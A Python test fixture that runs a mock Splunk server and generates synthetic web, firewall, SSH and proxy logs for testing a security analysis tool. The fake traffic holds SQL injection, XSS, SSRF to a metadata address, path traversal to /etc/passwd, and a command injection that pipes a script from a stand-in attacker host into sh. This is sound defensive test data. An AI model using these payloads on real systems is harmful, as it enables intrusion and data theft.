"""Mock Splunk Web for end-to-end tests of Voyager (python tests/mock_splunk.py PORT).

Answers the REST calls the exporter makes (config, current-context, jobs, results, control) for:
- the network analysis aggregation (... | stats ... by site uri_path uri_query) over synthetic web traffic;
- the entity mapper's stage-1 counts (stats count by index sourcetype _time) and raw pulls.
All data is made up: documentation address ranges and *.example names.
"""
import csv
import io
import itertools
import json
import random
import re
import sys
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

random.seed(7)
T0 = int(datetime(2026, 10, 20, tzinfo=timezone.utc).timestamp())
EV = []   # t, index, sourcetype, host, raw, web (dict for web events)


SIZES = random.Random(7)   # own generator: sizes don't change the traffic drawn from `random`


def web(t, ip, site, path, query, status=200, action="allowed", resp=None):
    uri = path + ("?" + query if query else "")
    cs, sc = len(uri) + 350, resp or SIZES.randint(3000, 6000)
    ts = datetime.fromtimestamp(t, timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    raw = f'{ip} - - [{ts}] "GET {uri} HTTP/1.1" {status} 512 "-" "Mozilla/5.0" site={site}'
    EV.append({"t": t, "index": "web", "sourcetype": "access_combined", "host": "web-01", "raw": raw,
               "web": {"site": site, "uri_path": path, "uri_query": query, "src": ip, "status": str(status), "action": action,
                       "cs_bytes": cs, "sc_bytes": sc}})


def other(t, index, st, host, raw):
    EV.append({"t": t, "index": index, "sourcetype": st, "host": host, "raw": raw})


# normal traffic, 3 days
for i in range(1500):
    t = T0 + random.randint(0, 3 * 86400)
    web(t, f"192.0.2.{random.randint(1, 60)}", random.choice(["shop.example", "app.example"]),
        random.choice(["/", "/search", "/item", "/login"]), random.choice(["", "q=shoes", "id=" + str(random.randint(1, 999))]))
# attacker 1: SQL injection on the shop, day 2 02:10
A1, A2, CB = "203.0.113.7", "198.51.100.23", "cb.attacker.example"
t = T0 + 86400 + 2 * 3600 + 600
for q in ["q=%27", "q=%27%20OR%201%3D1--", "q=%27%20UNION%20SELECT%20user%2Cpassword%20FROM%20users--",
          "q=1%27%20AND%20SLEEP(5)--"]:
    for k in range(3):
        web(t, A1, "shop.example", "/search", q, 500)
        t += 20
# attacker 1 later: enumeration (03:xx) then extraction (04:xx) on the same parameter
t = T0 + 86400 + 3 * 3600 + 300
for q in ["q=%27%20UNION%20SELECT%20COUNT(*)%20FROM%20information_schema.tables--",
          "q=%27%20AND%20(SELECT%20LENGTH(password)%20FROM%20users%20LIMIT%201)%3E5--",
          "q=%27%20UNION%20SELECT%20table_name%2Ccolumn_name%20FROM%20information_schema.columns--"]:
    web(t, A1, "shop.example", "/search", q, 200)
    t += 400
t = T0 + 86400 + 4 * 3600 + 120
for q in ["q=%27%20UNION%20SELECT%20email%2Cpassword_hash%20FROM%20customers--",
          "q=%27%20AND%20extractvalue(1%2Cconcat(0x7e%2C(SELECT%20password_hash%20FROM%20customers%20LIMIT%201)))--",
          "q=%27%20UNION%20SELECT%20card_number%2Cexpiry%2Ccvv%20FROM%20payments%20WHERE%20id%3E0--"]:
    web(t, A1, "shop.example", "/search", q, 200, resp=SIZES.randint(180000, 420000))
    t += 300
# a scanner that only probes, both sites
A3 = "192.0.2.200"
t = T0 + 2 * 86400 + 3600
for site in ("shop.example", "app.example"):
    for q in ["id=1%27", "id=1%20AND%201%3D1", "id=%3Cscript%3Ealert(1)%3C%2Fscript%3E"]:
        web(t, A3, site, "/item", q, 400)
        t += 60
# attacker 2: SSRF, file read and command injection on the app, day 2 02:59
t = T0 + 86400 + 2 * 3600 + 59 * 60
for q in ["url=http%3A%2F%2F127.0.0.1%3A7001%2Fconsole", "url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"]:
    for k in range(4):
        web(t, A2, "app.example", "/api/proxy", q)
        t += 30
web(t + 60, A2, "app.example", "/download", "file=..%2F..%2F..%2F..%2Fetc%2Fpasswd")
# credentials in URLs: an SSRF carrying a user and password, and a login sent with GET by an ordinary user
web(t + 120, A2, "files.example", "/fetch", "url=http%3A%2F%2Fsvc_backup%3AW1nter%2523Pass%40192.168.10.5%2Fadmin")
for k in range(3):
    web(T0 + 86400 + 9 * 3600 + k * 600, "10.20.30.40", "shop.example", "/account/login",
        "username=jdoe&password=Summer2026%21&remember=1", 302)
web(t + 300, A2, "app.example", "/ping", f"host=127.0.0.1%3Bcurl%20http%3A%2F%2F{CB}%2Fx.sh%7Csh")
# the same actors elsewhere
for k in range(30):
    other(T0 + 86400 + 2 * 3600 + 50 * 60 + k * 20, "net", "fw:traffic", "fw-01",
          f"action=allowed src={A2} dst=10.0.0.5 dport=443 proto=tcp")
for k in range(8):
    other(T0 + 86400 + 3 * 3600 + k * 40, "os", "linux_secure", "app-01",
          f"sshd[2211]: Failed password for invalid user admin from {A2} port {40000 + k} ssh2")
other(T0 + 86400 + 3 * 3600 + 10 * 60, "proxy", "squid", "proxy-01",
      f"TCP_MISS/200 2048 GET http://{CB}/x.sh - DIRECT/{CB} text/x-sh client=10.0.0.5 note=" + "pad " * 250)
for k in range(5):
    other(T0 + 86400 + 1800 + k * 60, "net", "fw:traffic", "fw-01", f"action=blocked src={A1} dst=10.0.0.8 dport=22 proto=tcp")

JOBS, SEQ = {}, itertools.count(1)
HOLD_BEFORE = None   # tests: jobs whose window starts before this epoch stay running until it is set back to None
PROFILE_SUFFIX = ""  # tests: appended to the raw events the source profiler samples (a changed shape)


def quoted(s):
    return [re.sub(r"\\(.)", r"\1", q) for q in re.findall(r'"((?:[^"\\]|\\.)*)"', s)]


def iso(t):
    return datetime.fromtimestamp(t, timezone.utc).isoformat(timespec="milliseconds")


def profiler(search):
    """The source profiler (stage 4): the inventory, and per sourcetype a 1,000-event sample and its fieldsummary.
    The time range is ignored (this data is fixed in the past)."""
    if "| stats count by index, sourcetype" in search:
        agg = {}
        for ev in EV:
            agg[(ev["index"], ev["sourcetype"])] = agg.get((ev["index"], ev["sourcetype"]), 0) + 1
        return [{"index": i, "sourcetype": s, "count": c} for (i, s), c in sorted(agg.items())], ["index", "sourcetype", "count"]
    m = re.search(r'sourcetype="((?:[^"\\]|\\.)*)"', search)
    if m and "| stats count AS events, " in search:          # V11: the families' signature counts (stats only)
        from voyager import families
        st = re.sub(r"\\(.)", r"\1", m.group(1))
        raws = [ev["raw"] for ev in EV if ev["sourcetype"] == st]
        head = re.search(r"\| head (\d+) ", search)
        raws = raws[:int(head.group(1))] if head else raws
        row = {"events": len(raws)}
        for f in families.FAMILIES:
            row[f.name] = sum(any(re.search(r, raw) for r in f.signature) for raw in raws)
        return [row], ["events", *[f.name for f in families.FAMILIES]]
    if not m or "| head 1000" not in search:
        return None
    st = re.sub(r"\\(.)", r"\1", m.group(1))
    evs = [ev for ev in EV if ev["sourcetype"] == st][:1000]
    if "| fieldsummary" in search:
        rows = []
        for f in ("host", "index", "sourcetype"):
            c = {}
            for ev in evs:
                c[ev[f]] = c.get(ev[f], 0) + 1
            rows.append({"field": f, "count": len(evs), "distinct_count": len(c),
                         "values": json.dumps([{"value": v, "count": k} for v, k in c.items()])})
        return rows, ["field", "count", "distinct_count", "values"]
    return ([{"_time": iso(ev["t"]), "_raw": ev["raw"] + PROFILE_SUFFIX, "index": ev["index"], "sourcetype": st,
              "source": f"/var/log/{ev['index']}.log", "host": ev["host"]} for ev in evs],
            ["_time", "_raw", "index", "sourcetype", "source", "host"])


def run(search, e, l):
    got = profiler(search)
    if got is not None:
        return got
    # Splunktego transforms: terms, or host="..." terms, never a pipe (the entity mapper's searches also start
    # with index=* but end in | stats or | eval)
    if re.match(r"\s*search\s+index=\*\s", search) and "|" not in search:
        hosts = [re.sub(r"\\(.)", r"\1", h).lower() for h in re.findall(r'host="((?:[^"\\]|\\.)*)"', search)]
        terms = [q.lower() for q in quoted(search)]
        hit = (lambda ev: ev["host"].lower() in hosts) if hosts else (lambda ev: any(t in ev["raw"].lower() for t in terms))
        rows = [{"_time": iso(ev["t"]), "_raw": ev["raw"], "index": ev["index"], "sourcetype": ev["sourcetype"],
                 "host": ev["host"]} for ev in sorted(EV, key=lambda x: -x["t"]) if e <= ev["t"] < l and hit(ev)]
        return rows, ["_time", "_raw", "index", "sourcetype", "host"]
    if "by site uri_path uri_query" in search:      # network analysis aggregation
        g = {}
        for ev in EV:
            w = ev.get("web")
            if w and e <= ev["t"] < l:
                k = (w["site"], w["uri_path"], w["uri_query"])
                r = g.setdefault(k, {"site": k[0], "uri_path": k[1], "uri_query": k[2], "count": 0, "et": ev["t"],
                                     "lt": ev["t"], "src": set(), "status": set(), "action": set()})
                r["count"] += 1
                r["et"], r["lt"] = min(r["et"], ev["t"]), max(r["lt"], ev["t"])
                r["src"].add(w["src"]); r["status"].add(w["status"]); r["action"].add(w["action"])
                if "sum(req_bytes)" in search:
                    r["req_bytes"] = r.get("req_bytes", 0) + w["cs_bytes"]; r["req_n"] = r.get("req_n", 0) + 1
                if "sum(resp_bytes)" in search:
                    r["resp_bytes"] = r.get("resp_bytes", 0) + w["sc_bytes"]; r["resp_n"] = r.get("resp_n", 0) + 1
                    r["resp_max"] = max(r.get("resp_max", 0), w["sc_bytes"])
        rows = []
        for r in g.values():
            rows.append({**r, "count": str(r["count"]), "et": f"{r['et']:.3f}", "lt": f"{r['lt']:.3f}",
                         "src": sorted(r["src"]) if len(r["src"]) > 1 else next(iter(r["src"])),
                         "status": sorted(r["status"]) if len(r["status"]) > 1 else next(iter(r["status"])),
                         "action": next(iter(r["action"])),
                         **{k: str(r[k]) for k in ("req_bytes", "req_n", "resp_bytes", "resp_n", "resp_max") if k in r}})
        return rows, ["site", "uri_path", "uri_query", "count", "et", "lt", "src", "status", "action",
                      "req_bytes", "req_n", "resp_bytes", "resp_n", "resp_max"]
    qs = quoted(search)
    # values searched together: s<i>=if(searchmatch("<terms>"),1,0) / if(searchmatch("<terms>"),"<i>",null())
    marks = [(i, [q.lower() for q in quoted(re.sub(r"\\(.)", r"\1", t))]) for i, t in
             re.findall(r'(?:s(\d+)=)?if\(searchmatch\("((?:[^"\\]|\\.)*)"\)', search)]
    if marks and "stats count" in search:                       # entity mapper, stage 1 of several values
        cols = [f"s{i}" for i, _ in marks]
        agg = {}
        for ev in EV:
            low = ev["raw"].lower()
            hit = [any(t in low for t in ts) for _, ts in marks]
            if e <= ev["t"] < l and any(hit):
                k = (ev["index"], ev["sourcetype"], int(ev["t"] // 3600 * 3600))
                r = agg.setdefault(k, [0] * (len(marks) + 1))
                r[0] += 1
                for j, h in enumerate(hit):
                    r[j + 1] += int(h)
        rows = [{"index": i, "sourcetype": s_, "_time": iso(t), "count": str(r[0]), **{c: str(v) for c, v in zip(cols, r[1:])}}
                for (i, s_, t), r in sorted(agg.items(), key=lambda x: x[0][2])]
        return rows, ["index", "sourcetype", "_time", "count", *cols]
    if marks:                                                   # raw pull of several values, tagged
        tags = [re.search(r'"(\d+)",null', m.group(0)).group(1) for m in
                re.finditer(r'if\(searchmatch\("(?:[^"\\]|\\.)*"\),"\d+",null\(\)\)', search)]
        idx, st = qs[0], qs[1]
        rows = []
        for ev in sorted(EV, key=lambda x: x["t"]):
            if ev["index"] != idx or ev["sourcetype"] != st or not e <= ev["t"] < l:
                continue
            low = ev["raw"].lower()
            got = [tag for tag, (_, ts) in zip(tags, marks) if any(t in low for t in ts)]
            if got:
                rows.append({"_time": iso(ev["t"]), "_raw": ev["raw"], "index": ev["index"], "sourcetype": ev["sourcetype"],
                             "host": ev["host"], "voyager_seeds": got if len(got) > 1 else got[0]})
        return rows, ["_time", "_raw", "index", "sourcetype", "host", "voyager_seeds"]
    if "stats count by index sourcetype _time" in search:    # entity mapper, stage 1
        iocs = [q.lower() for q in qs]
        agg = {}
        for ev in EV:
            if e <= ev["t"] < l and any(i in ev["raw"].lower() for i in iocs):
                k = (ev["index"], ev["sourcetype"], int(ev["t"] // 3600 * 3600))
                agg[k] = agg.get(k, 0) + 1
        rows = [{"index": i, "sourcetype": s, "_time": iso(t), "count": c} for (i, s, t), c in sorted(agg.items(), key=lambda x: x[0][2])]
        return rows, ["index", "sourcetype", "_time", "count"]
    idx, st, iocs = qs[0], qs[1], [q.lower() for q in qs[2:]]   # entity mapper, raw pull
    rows = [{"_time": iso(ev["t"]), "_raw": ev["raw"], "index": ev["index"], "sourcetype": ev["sourcetype"], "host": ev["host"]}
            for ev in sorted(EV, key=lambda x: x["t"]) if ev["index"] == idx and ev["sourcetype"] == st
            and e <= ev["t"] < l and any(i in ev["raw"].lower() for i in iocs)]
    return rows, ["_time", "_raw", "index", "sourcetype", "host"]


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def send(self, code, body, ct="application/json"):
        b = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ct)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        u, q = urlparse(self.path), parse_qs(urlparse(self.path).query)
        if "splunkd_8000=expired" in (self.headers.get("Cookie") or "") and "/splunkd/" in u.path:
            return self.send(401, "{}")       # a session whose splunkd half has ended
        if u.path.endswith("/config"):
            return self.send(200, json.dumps({"USERNAME": "tester", "DEFAULT_NAMESPACE": "search"}))
        if u.path.endswith("/current-context"):
            return self.send(200, json.dumps({"entry": [{"content": {"username": "tester"}}]}))
        parts = u.path.split("/")
        if "jobs" not in parts:
            return self.send(404, "{}")
        j = JOBS.get(parts[parts.index("jobs") + 1])
        if not j or j.get("gone"):
            return self.send(404, "{}")
        if parts[-1] in ("results", "events"):
            off, cnt = int(q["offset"][0]), int(q["count"][0])
            page = j["rows"][off:off + cnt]
            if q["output_mode"][0] == "json":
                return self.send(200, json.dumps({"results": page}))
            s = io.StringIO()
            w = csv.DictWriter(s, fieldnames=j["cols"])
            w.writeheader()
            w.writerows(page)
            return self.send(200, s.getvalue(), "text/csv")
        n = len(j["rows"])
        held = HOLD_BEFORE is not None and j["earliest"] < HOLD_BEFORE
        return self.send(200, json.dumps({"entry": [{"content": {
            "isDone": not held, "dispatchState": "RUNNING" if held else "DONE", "doneProgress": 1, "resultCount": n, "eventCount": n, "scanCount": n,
            "runDuration": 1, "reportSearch": "stats" if "stats" in j["search"] else "", "messages": [], "ttl": 600}}]}))

    def do_POST(self):
        body = parse_qs(self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode())
        if self.path.endswith("/control"):
            sid = self.path.split("/")[-2]
            if sid in JOBS and body.get("action", [""])[0] == "cancel":
                JOBS[sid]["gone"] = True
            return self.send(200, "{}")
        search = body["search"][0]
        rows, cols = run(search, int(float(body["earliest_time"][0])), int(float(body["latest_time"][0])))
        sid = f"job.{next(SEQ)}"
        JOBS[sid] = {"rows": rows, "cols": cols, "search": search, "earliest": int(float(body["earliest_time"][0]))}
        return self.send(201, json.dumps({"sid": sid}))

    def do_DELETE(self):
        parts = urlparse(self.path).path.split("/")
        if "jobs" in parts:
            JOBS.get(parts[parts.index("jobs") + 1], {})["gone"] = True
        return self.send(200, "{}")


if __name__ == "__main__":
    ThreadingHTTPServer(("127.0.0.1", int(sys.argv[1])), H).serve_forever()
